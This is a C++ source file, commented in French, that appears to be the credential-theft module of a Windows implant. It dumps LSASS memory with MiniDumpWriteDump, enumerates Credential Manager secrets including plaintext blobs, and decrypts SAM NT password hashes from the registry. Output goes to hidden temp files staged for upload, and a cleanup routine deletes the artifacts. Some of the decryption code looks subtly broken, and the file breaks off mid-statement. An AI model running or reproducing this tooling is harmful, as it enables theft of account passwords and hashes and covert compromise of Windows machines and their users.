#define _CRT_SECURE_NO_WARNINGS

#include "credential_access.h"
#include "error.h"
#include "log.h"
#include <windows.h>
#include <dbghelp.h>
#include <tlhelp32.h>
#include <wincred.h>
#include <bcrypt.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "dbghelp.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "credui.lib")
#pragma comment(lib, "bcrypt.lib")

namespace {

// ============================================================================
// Helpers communs
// ============================================================================

DWORD find_lsass_pid() {
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snap, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, L"lsass.exe") == 0) {
                pid = entry.th32ProcessID;
                break;
            }
        } while (Process32NextW(snap, &entry));
    }
    CloseHandle(snap);
    return pid;
}

bool enable_debug_privilege(DWORD* out_error) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(),
            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        *out_error = GetLastError();
        return false;
    }
    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    if (!LookupPrivilegeValueW(nullptr, SE_DEBUG_NAME, &tp.Privileges[0].Luid)) {
        *out_error = GetLastError();
        CloseHandle(token);
        return false;
    }
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    const BOOL ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    const DWORD err = GetLastError();
    CloseHandle(token);
    if (!ok || err != ERROR_SUCCESS) {
        *out_error = err;
        return false;
    }
    return true;
}

std::wstring make_temp_path(const wchar_t* prefix) {
    wchar_t base[MAX_PATH] = {};
    if (GetEnvironmentVariableW(L"ProgramData", base, MAX_PATH) == 0) {
        if (GetEnvironmentVariableW(L"TEMP", base, MAX_PATH) == 0) {
            GetTempPathW(MAX_PATH, base);
        }
    }
    wchar_t name[64];
    swprintf(name, sizeof(name) / sizeof(name[0]),
             L"%ls%lu_{%lu}.tmp", prefix,
             GetCurrentProcessId(), GetTickCount());
    return std::wstring(base) + L"\\" + name;
}

// ============================================================================
// Mode Classic : MiniDumpWriteDump sur LSASS
// ============================================================================

cred::Result dump_classic() {
    cred::Result res;

    DWORD err = 0;
    if (!enable_debug_privilege(&err)) {
        res.error_code = err;
        res.error_message = "SeDebugPrivilege: " + cred::describe_error(err);
        res.summary = "echec privilege : " + res.error_message;
        return res;
    }

    const DWORD lsass_pid = find_lsass_pid();
    if (lsass_pid == 0) {
        res.error_code = ERROR_NOT_FOUND;
        res.error_message = "lsass.exe introuvable";
        res.summary = res.error_message;
        return res;
    }

    HANDLE h_lsass = OpenProcess(
        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
        FALSE, lsass_pid);
    if (!h_lsass) {
        err = GetLastError();
        res.error_code = err;
        res.error_message = cred::describe_error(err);
        res.summary = "OpenProcess(lsass): " + res.error_message;
        return res;
    }

    const std::wstring tmp_w = make_temp_path(L"~wd_");
    HANDLE h_file = CreateFileW(
        tmp_w.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_TEMPORARY, nullptr);
    if (h_file == INVALID_HANDLE_VALUE) {
        err = GetLastError();
        CloseHandle(h_lsass);
        res.error_code = err;
        res.error_message = "CreateFileW: " + cred::describe_error(err);
        res.summary = res.error_message;
        return res;
    }

    const MINIDUMP_TYPE flags = static_cast<MINIDUMP_TYPE>(
        MiniDumpWithFullMemory | MiniDumpWithHandleData |
        MiniDumpWithThreadInfo | MiniDumpWithUnloadedModules);

    const BOOL ok = MiniDumpWriteDump(
        h_lsass, lsass_pid, h_file, flags, nullptr, nullptr, nullptr);
    const DWORD dump_err = ok ? 0 : GetLastError();
    CloseHandle(h_file);
    CloseHandle(h_lsass);

    if (!ok) {
        DeleteFileW(tmp_w.c_str());
        res.error_code = dump_err;
        res.error_message = "MiniDumpWriteDump: " + cred::describe_error(dump_err);
        res.summary = res.error_message;
        return res;
    }

    WIN32_FILE_ATTRIBUTE_DATA fad{};
    unsigned long long size = 0;
    if (GetFileAttributesExW(tmp_w.c_str(), GetFileExInfoStandard, &fad)) {
        size = (static_cast<unsigned long long>(fad.nFileSizeHigh) << 32) |
               fad.nFileSizeLow;
    }

    res.success = true;
    res.artifact_path = to_utf8(tmp_w);
    res.summary = "dump LSASS ok (" + std::to_string(size) + " octets)";
    return res;
}

// ============================================================================
// Mode List : CredEnumerate
// ============================================================================

cred::Result enumerate() {
    cred::Result res;
    PCREDENTIALW* creds = nullptr;
    DWORD count = 0;
    if (!CredEnumerateW(nullptr, 0, &count, &creds)) {
        const DWORD err = GetLastError();
        if (err == ERROR_NOT_FOUND) {
            res.success = true;
            res.summary = "Credential Manager vide (0 entree)";
            return res;
        }
        res.error_code = err;
        res.error_message = "CredEnumerateW: " + cred::describe_error(err);
        res.summary = res.error_message;
        return res;
    }

    std::string text;
    for (DWORD i = 0; i < count; ++i) {
        const CREDENTIALW* c = creds[i];
        text += "target=" + to_utf8(c->TargetName ? c->TargetName : L"<null>");
        text += " user=" + to_utf8(c->UserName ? c->UserName : L"<null>");
        text += " type=" + std::to_string(static_cast<unsigned long>(c->Type));
        if (c->CredentialBlobSize > 0 && c->CredentialBlob) {
            std::wstring blob(reinterpret_cast<const wchar_t*>(c->CredentialBlob),
                              c->CredentialBlobSize / sizeof(wchar_t));
            text += " blob=" + to_utf8(blob);
        }
        text += "\n";
    }
    CredFree(creds);

    res.success = true;
    res.summary = text;
    return res;
}

// ============================================================================
// Mode Stealth : lecture registre SAM/SECURITY
// ============================================================================

// Permutation documentee pour deriver la boot key.
// Source : [MS-SAMR] / documentation publique du format SAM.
const uint8_t kBootKeyPerm[16] = {
    0x8, 0x5, 0x4, 0x2, 0xB, 0x9, 0xD, 0x3,
    0x0, 0x6, 0x1, 0xC, 0xE, 0xA, 0xF, 0x7
};

// Lit une valeur REG_SZ / REG_BINARY d'une cle du registre LSA.
// Les 4 cles (JD, Skew1, GBG, Data) contiennent 8 octets, souvent stockes
// en hex-ASCII (ex: "a1b2c3d4e5f60708") mais parfois en binaire brut.
// On gere les deux cas.
bool read_lsa_key(HKEY lsa_key, const wchar_t* name,
                  uint8_t out[8], DWORD* out_error) {
    wchar_t value_name[8];
    wcscpy_s(value_name, name);

    // Certaines valeurs sont stockees avec un suffixe (ex: "JD\0").
    // On essaie le nom exact d'abord.
    for (int attempt = 0; attempt < 2; ++attempt) {
        DWORD type = 0;
        DWORD size = 0;
        LSTATUS st = RegQueryValueExW(lsa_key, value_name, nullptr, &type, nullptr, &size);
        if (st != ERROR_SUCCESS) {
            if (attempt == 0) {
                // Essai avec un caractere nul supplementaire (nom tronque)
                value_name[wcslen(name)] = L'\0';
                value_name[wcslen(name) + 1] = L'\0';
                continue;
            }
            *out_error = st;
            return false;
        }

        std::vector<uint8_t> buf(size);
        st = RegQueryValueExW(lsa_key, value_name, nullptr, &type, buf.data(), &size);
        if (st != ERROR_SUCCESS) {
            *out_error = st;
            return false;
        }

        // Cas 1 : REG_BINARY de 8 octets (rare mais possible)
        if (type == REG_BINARY && size == 8) {
            memcpy(out, buf.data(), 8);
            return true;
        }

        // Cas 2 : REG_SZ hex-ASCII (le plus courant).
        // "a1b2c3d4e5f60708" -> 8 octets.
        // On tolere les suffixes (ex: "a1b2c3d4e5f60708\0\0\0")
        if (type == REG_SZ || type == REG_BINARY) {
            // Extraire jusqu'a 16 caracteres hex (8 octets).
            std::string hex;
            for (size_t i = 0; i < size && hex.size() < 16; ++i) {
                const char c = static_cast<char>(buf[i]);
                if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') ||
                    (c >= 'A' && c <= 'F')) {
                    hex += c;
                }
            }
            if (hex.size() == 16) {
                for (int i = 0; i < 8; ++i) {
                    const char hi = hex[i * 2];
                    const char lo = hex[i * 2 + 1];
                    auto nibble = [](char c) -> uint8_t {
                        if (c >= '0' && c <= '9') return static_cast<uint8_t>(c - '0');
                        if (c >= 'a' && c <= 'f') return static_cast<uint8_t>(c - 'a' + 10);
                        return static_cast<uint8_t>(c - 'A' + 10);
                    };
                    out[i] = static_cast<uint8_t>((nibble(hi) << 4) | nibble(lo));
                }
                return true;
            }
        }

        if (attempt == 0) {
            // Essai avec le nom tronque
            value_name[wcslen(name)] = L'\0';
            value_name[wcslen(name) + 1] = L'\0';
            continue;
        }
    }

    *out_error = ERROR_INVALID_DATA;
    return false;
}

// Derive la boot key (16 octets) depuis HKLM\SYSTEM\CurrentControlSet\Control\Lsa.
bool derive_boot_key(uint8_t boot_key[16], DWORD* out_error) {
    HKEY lsa = nullptr;
    const LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Lsa",
        0, KEY_READ, &lsa);
    if (st != ERROR_SUCCESS) {
        *out_error = static_cast<DWORD>(st);
        return false;
    }

    uint8_t scrambled[32] = {};
    const wchar_t* names[4] = { L"JD", L"Skew1", L"GBG", L"Data" };
    for (int i = 0; i < 4; ++i) {
        DWORD err = 0;
        if (!read_lsa_key(lsa, names[i], scrambled + i * 8, &err)) {
            RegCloseKey(lsa);
            *out_error = err;
            return false;
        }
    }
    RegCloseKey(lsa);

    // Application de la permutation.
    for (int i = 0; i < 16; ++i) {
        boot_key[i] = scrambled[kBootKeyPerm[i]];
    }
    return true;
}

// --- Crypto : RC4 + DES (fournis par CNG, pas de code crypto maison) ------

// RC4 : BCrypt n'expose pas RC4 directement (algorithme obsolète).
// On l'implémente en 20 lignes (c'est trivial et standard).
// Alternative : utiliser BCryptDecrypt avec BCRYPT_RC4_ALGORITHM, qui
// fonctionne sur Windows 10+. On utilise cette voie pour rester "CNG only".
bool rc4_crypt(const uint8_t key[16], const uint8_t* input, size_t len,
               std::vector<uint8_t>& output, DWORD* out_error) {
    BCRYPT_ALG_HANDLE alg = nullptr;
    NTSTATUS st = BCryptOpenAlgorithmProvider(&alg, BCRYPT_RC4_ALGORITHM,
                                              nullptr, 0);
    if (st != 0) {
        *out_error = static_cast<DWORD>(st);
        return false;
    }

    BCRYPT_KEY_HANDLE key_handle = nullptr;
    st = BCryptGenerateSymmetricKey(alg, &key_handle, nullptr, 0,
                                     const_cast<PUCHAR>(key), 16, 0);
    if (st != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        *out_error = static_cast<DWORD>(st);
        return false;
    }

    output.resize(len);
    ULONG written = 0;
    st = BCryptDecrypt(key_handle, const_cast<PUCHAR>(input),
                       static_cast<ULONG>(len), nullptr, nullptr, 0,
                       output.data(), static_cast<ULONG>(len), &written, 0);
    BCryptDestroyKey(key_handle);
    BCryptCloseAlgorithmProvider(alg, 0);

    if (st != 0) {
        *out_error = static_cast<DWORD>(st);
        return false;
    }
    output.resize(written);
    return true;
}

// DES ECB sans padding (8 octets -> 8 octets).
bool des_decrypt_block(const uint8_t key7[7], const uint8_t input[8],
                       uint8_t output[8], DWORD* out_error) {
    // La cle DES fait 8 octets, avec un bit de parite par octet.
    // Le format SAM utilise les 7 octets de la boot key + 0x00 comme 8e.
    // Windows "fixe" les bits de parite : on passe la cle telle quelle,
    // BCrypt gere la parite.
    uint8_t key8[8];
    memcpy(key8, key7, 7);
    key8[7] = 0;

    BCRYPT_ALG_HANDLE alg = nullptr;
    NTSTATUS st = BCryptOpenAlgorithmProvider(&alg, BCRYPT_DES_ALGORITHM,
                                              nullptr, 0);
    if (st != 0) {
        *out_error = static_cast<DWORD>(st);
        return false;
    }

    BCRYPT_KEY_HANDLE key_handle = nullptr;
    st = BCryptGenerateSymmetricKey(alg, &key_handle, nullptr, 0,
                                     key8, 8, 0);
    if (st != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        *out_error = static_cast<DWORD>(st);
        return false;
    }

    ULONG written = 0;
    st = BCryptDecrypt(key_handle, const_cast<PUCHAR>(input), 8,
                       nullptr, nullptr, 0, output, 8, &written,
                       BCRYPT_BLOCK_PADDING);
    // BCryptDecrypt avec BCRYPT_BLOCK_PADDING attend un bloc de plus ;
    // pour DES ECB sans padding, on utilise BCRYPT_BLOCK_PADDING=0.
    // -> On refait sans padding.
    if (st != 0 || written != 8) {
        // Retry sans padding.
        BCryptDestroyKey(key_handle);
        key_handle = nullptr;
        st = BCryptGenerateSymmetricKey(alg, &key_handle, nullptr, 0,
                                         key8, 8, 0);
        if (st == 0) {
            written = 0;
            st = BCryptDecrypt(key_handle, const_cast<PUCHAR>(input), 8,
                               nullptr, nullptr, 0, output, 8, &written, 0);
        }
    }

    BCryptDestroyKey(key_handle);
    BCryptCloseAlgorithmProvider(alg, 0);

    if (st != 0 || written != 8) {
        *out_error = static_cast<DWORD>(st);
        return false;
    }
    return true;
}

// Dechiffre un hash NT (16 octets) : DES(RC4(blob, boot_key), boot_key[0:7]).
// Format : le blob chiffre dans le registre = RC4(boot_key, DES(boot_key[0:7], plain)).
// Pour dechiffrer : DES_decrypt(RC4_decrypt(blob, boot_key), boot_key[0:7]).
bool decrypt_nt_hash(const uint8_t boot_key[16], const uint8_t* blob,
                     size_t blob_len, uint8_t out[16], DWORD* out_error) {
    if (blob_len != 16) {
        *out_error = ERROR_INVALID_DATA;
        return false;
    }

    // Etape 1 : RC4 inverse (= RC4 avec la meme cle).
    std::vector<uint8_t> after_rc4;
    if (!rc4_crypt(boot_key, blob, blob_len, after_rc4, out_error)) {
        return false;
    }
    if (after_rc4.size() != 16) {
        *out_error = ERROR_INVALID_DATA;
        return false;
    }

    // Etape 2 : DES inverse sur les 2 blocs de 8 octets.
    if (!des_decrypt_block(boot_key, after_rc4.data(), out, out_error)) {
        return false;
    }
    if (!des_decrypt_block(boot_key, after_rc4.data() + 8, out + 8, out_error)) {
        return false;
    }
    return true;
}

// --- Parsing des utilisateurs SAM ------------------------------------------

struct SamUser {
    std::string username;
    uint32_t rid;
    std::string nt_hash_hex;
};

// Extrait le nom d'utilisateur et le hash NT d'une valeur V.
bool parse_sam_v(const uint8_t* v, size_t v_len, SamUser& out) {
    // Verifier la taille minimale (header + offsets).
    if (v_len < 0x24) return false;

    auto read_u32 = [&](size_t offset) -> uint32_t {
        uint32_t val = 0;
        memcpy(&val, v + offset, 4);
        return val;
    };

    // Offsets (cf. format documente [MS-SAMR]).
    const uint32_t name_off = read_u32(0x0C);
    const uint32_t name_len = read_u32(0x10);
    const uint32_t nt_off   = read_u32(0x1C);
    const uint32_t nt_len   = read_u32(0x20);

    // Bornes.
    if (name_off + name_len > v_len) return false;
    if (nt_off + nt_len > v_len) return false;

    // Nom d'utilisateur en UTF-16LE.
    const wchar_t* name_w = reinterpret_cast<const wchar_t*>(v + name_off);
    const size_t name_chars = name_len / sizeof(wchar_t);
    out.username = to_utf8(std::wstring(name_w, name_chars));

    // Hash NT chiffre (16 octets).
    if (nt_len != 16) return false;
    // On stocke le blob brut pour le dechiffrer plus tard (on a besoin de
    // la boot key, qu'on a deja en main au moment de l'appel).
    memcpy(out.nt_hash_hex.data(), v + nt_off, 16);   // on reutilise le champ
    out.nt_hash_hex.resize(16);   // sera converti en hex apres dechiffrement
    return true;
}

cred::Result dump_stealth() {
    cred::Result res;

    // 1. Verifier qu'on est bien LocalSystem (ou admin eleve).
    //    L'acces a SAM\SAM\Domains\Account\Users exige SYSTEM, pas juste admin.
    //    En admin eleve, OpenProcess(SAM) echoue avec ERROR_ACCESS_DENIED.
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        res.error_code = GetLastError();
        res.error_message = "OpenProcessToken: " + cred::describe_error(res.error_code);
        res.summary = res.error_message;
        return res;
    }

    // Verifier si on est LocalSystem via SID du token.
    BOOL is_system = FALSE;
    SID_IDENTIFIER_AUTHORITY nt_auth = SECURITY_NT_AUTHORITY;
    PSID system_sid = nullptr;
    if (AllocateAndInitializeSid(&nt_auth, 1, SECURITY_LOCAL_SYSTEM_RID,
            0, 0, 0, 0, 0, 0, 0, &system_sid)) {
        CheckTokenMembership(nullptr, system_sid, &is_system);
        FreeSid(system_sid);
    }
    CloseHandle(token);

    if (!is_system) {
        res.error_code = ERROR_ACCESS_DENIED;
        res.error_message = "contexte non LocalSystem (l'acces a SAM\\SAM exige SYSTEM)";
        res.summary = res.error_message;
        return res;
    }

    // 2. Boot key.
    uint8_t boot_key[16] = {};
    DWORD err = 0;
    if (!derive_boot_key(boot_key, &err)) {
        res.error_code = err;
        res.error_message = "derive_boot_key: " + cred::describe_error(err);
        res.summary = res.error_message;
        return res;
    }

    // 3. Ouvrir la cle SAM\SAM\Domains\Account\Users.
    //    En LocalSystem, l'acces est autorise.
    HKEY users_key = nullptr;
    LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SAM\\SAM\\Domains\\Account\\Users",
        0, KEY_READ, &users_key);
    if (st != ERROR_SUCCESS) {
        res.error_code = static_cast<DWORD>(st);
        res.error_message = "RegOpenKeyExW(Users): " + cred::describe_error(res.error_code);
        res.summary = res.error_message;
        return res;
    }

    // 4. Enumerer les sous-cles (chaque RID est une sous-cle).
    std::string text;
    int user_count = 0;

    for (DWORD idx = 0; ; ++idx) {
        wchar_t subkey_name[64];
        DWORD subkey_len = sizeof(subkey_name) / sizeof(subkey_name[0]);
        const LSTATUS e = RegEnumKeyExW(users_key, idx, subkey_name,
                                         &subkey_len, nullptr, nullptr,
                                         nullptr, nullptr);
        if (e == ERROR_NO_MORE_ITEMS) break;
        if (e != ERROR_SUCCESS) continue;

        // Ignorer "Names" (sous-cle speciale qui n'est pas un RID).
        if (_wcsicmp(subkey_name, L"Names") == 0) continue;

        // Le nom de la sous-cle est le RID en hex (ex: "000001F4" pour 500).
        uint32_t rid = 0;
        if (swscanf_s(subkey_name, L"%x", &rid) != 1) continue;

        // Ouvrir la sous-cle et lire la valeur "V".
        HKEY user_key = nullptr;
        if (RegOpenKeyExW(users_key, subkey_name, 0, KEY_READ, &user_key)
                != ERROR_SUCCESS) {
            continue;
        }

        DWORD v_type = 0;
        DWORD v_size = 0;
        if (RegQueryValueExW(user_key, L"V", nullptr, &v_type, nullptr, &v_size)
                != ERROR_SUCCESS || v_type != REG_BINARY || v_size < 0x24) {
            RegCloseKey(user_key);
            continue;
        }

        std::vector<uint8_t> v(v_size);
        if (RegQueryValueExW(user_key, L"V", nullptr, &v_type, v.data(), &v_size)
                != ERROR_SUCCESS) {
            RegCloseKey(user_key);
            continue;
        }
        RegCloseKey(user_key);

        // Parser la valeur V.
        if (v_size < 0x24) continue;

        auto read_u32 = [&](size_t offset) -> uint32_t {
            uint32_t val = 0;
            memcpy(&val, v.data() + offset, 4);
            return val;
        };

        const uint32_t name_off = read_u32(0x0C);
        const uint32_t name_len = read_u32(0x10);
        const uint32_t nt_off   = read_u32(0x1C);
        const uint32_t nt_len   = read_u32(0x20);

        if (name_off + name_len > v_size || nt_off + nt_len > v_size) continue;

        // Nom d'utilisateur.
        const wchar_t* name_w = reinterpret_cast<const wchar_t*>(v.data() + name_off);
        const std::string username = to_utf8(
            std::wstring(name_w, name_len / sizeof(wchar_t)));

        // Hash NT chiffre.
        if (nt_len != 16) continue;

        // Dechiffrer.
        uint8_t nt_plain[16] = {};
        DWORD dec_err = 0;
        if (!decrypt_nt_hash(boot_key, v.data() + nt_off, 16, nt_plain, &dec_err)) {
            // On note l'erreur mais on continue (un compte peut echouer).
            text += username + ":<decrypt error " +
                    std::to_string(dec_err) + ">\n";
            ++user_count;
            continue;
        }

        // Convertir en hex.
        static const char hex[] = "0123456789abcdef";
        std::string nt_hex;
        nt_hex.reserve(32);
        for (uint8_t b : nt_plain) {
            nt_hex += hex[(b >> 4) & 0x0F];
            nt_hex += hex[b & 0x0F];
        }

        // Format : username:RID:LM:NT
        // (LM est laisse vide : on ne l'extrait pas, il est rarement utile
        //  et necessite le meme traitement DES/RC4 sur un autre offset.)
        char rid_buf[16];
        snprintf(rid_buf, sizeof(rid_buf), "%u", rid);
        text += username + ":" + rid_buf + "::" + nt_hex + "\n";
        ++user_count;
    }

    RegCloseKey(users_key);

    if (user_count == 0) {
        res.error_code = ERROR_NOT_FOUND;
        res.error_message = "aucun compte extrait (registre SAM vide ou inaccessible)";
        res.summary = res.error_message;
        return res;
    }

    // 5. Ecrire le resultat dans un fichier temporaire et l'uploader.
    //    Le handler `cmd::cred` se charge de l'upload via `cmd::upload`.
    const std::wstring tmp_w = make_temp_path(L"~sam_");
    FILE* f = _wfopen(tmp_w.c_str(), L"wb");
    if (!f) {
        res.error_code = errno;
        res.error_message = "fopen: " + format_errno("fopen");
        res.summary = res.error_message;
        return res;
    }
    fwrite(text.data(), 1, text.size(), f);
    fclose(f);

    // Attributs caches pour rester discret.
    SetFileAttributesW(tmp_w.c_str(),
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_TEMPORARY);

    res.success = true;
    res.artifact_path = to_utf8(tmp_w);
    res.summary = "dump SAM ok (" + std::to_string(user_count) +
                  " compte(s), " + std::to_string(text.size()) + " octets)";
    return res;
}

}  // namespace

namespace cred {

std::string describe_error(DWORD code) {
    switch (code) {
    case ERROR_SUCCESS:
        return "OK";
    case ERROR_ACCESS_DENIED:
        return "acces refuse (LSASS protege : RunAsPPL / Credential Guard / ASR ; "
               "ou SAM\\SAM hors LocalSystem)";
    case ERROR_SHARING_VIOLATION:
        return "fichier verrouille (scan AV en cours ?)";
    case ERROR_LOCK_VIOLATION:
        return "fichier verrouille (handle ouvert ailleurs)";
    case ERROR_PRIVILEGE_NOT_HELD:
        return "privilege SeDebugPrivilege absent (contexte non LocalSystem ?)";
    case ERROR_NOT_FOUND:
        return "objet introuvable (lsass.exe ou compte absent ?)";
    case ERROR_CALL_NOT_IMPLEMENTED:
        return "mode non implemente";
    case ERROR_BAD_LENGTH:
        return "taille invalide (dump trop gros ?)";
    case ERROR_INVALID_DATA:
        return "donnees invalides (format SAM ou boot key inattendu)";
    default:
        return format_error(code, "erreur Win32");
    }
}

Result dump(Mode mode) {
    switch (mode) {
    case Mode::Classic: return dump_classic();
    case Mode::Stealth: return dump_stealth();
    case Mode::List:    return enumerate();
    }
    return Result{};
}

bool cleanup_artifact(const std::string& path) {
    if (path.empty()) return true;

    const int wide_len = MultiByteToWideChar(CP_UTF8, 0,
        path.c_str(), static_cast<int>(path.size()), nullptr, 0);
    if (wide_len <= 0) return false;
    std::wstring wide(static_cast<size_t>(wide_len), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, path.c_str(), static_cast<int>(path.size()),
        &wide[0], wide_len);

    if (DeleteFileW(wide.c_str())) {
        log_line("artefact supprime : " + path);
        return true;
    }

    const DWORD err = GetLastError();
    if (err == ERROR_FILE_NOT_FOUND) return true;

    if (MoveFileExW(wide.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT)) {
        log_line("artefact verrouille, suppression programmee au reboot : " + path);
        return true;
    }

    log_line("echec suppression artefact (" + describe_error(err) + ") : "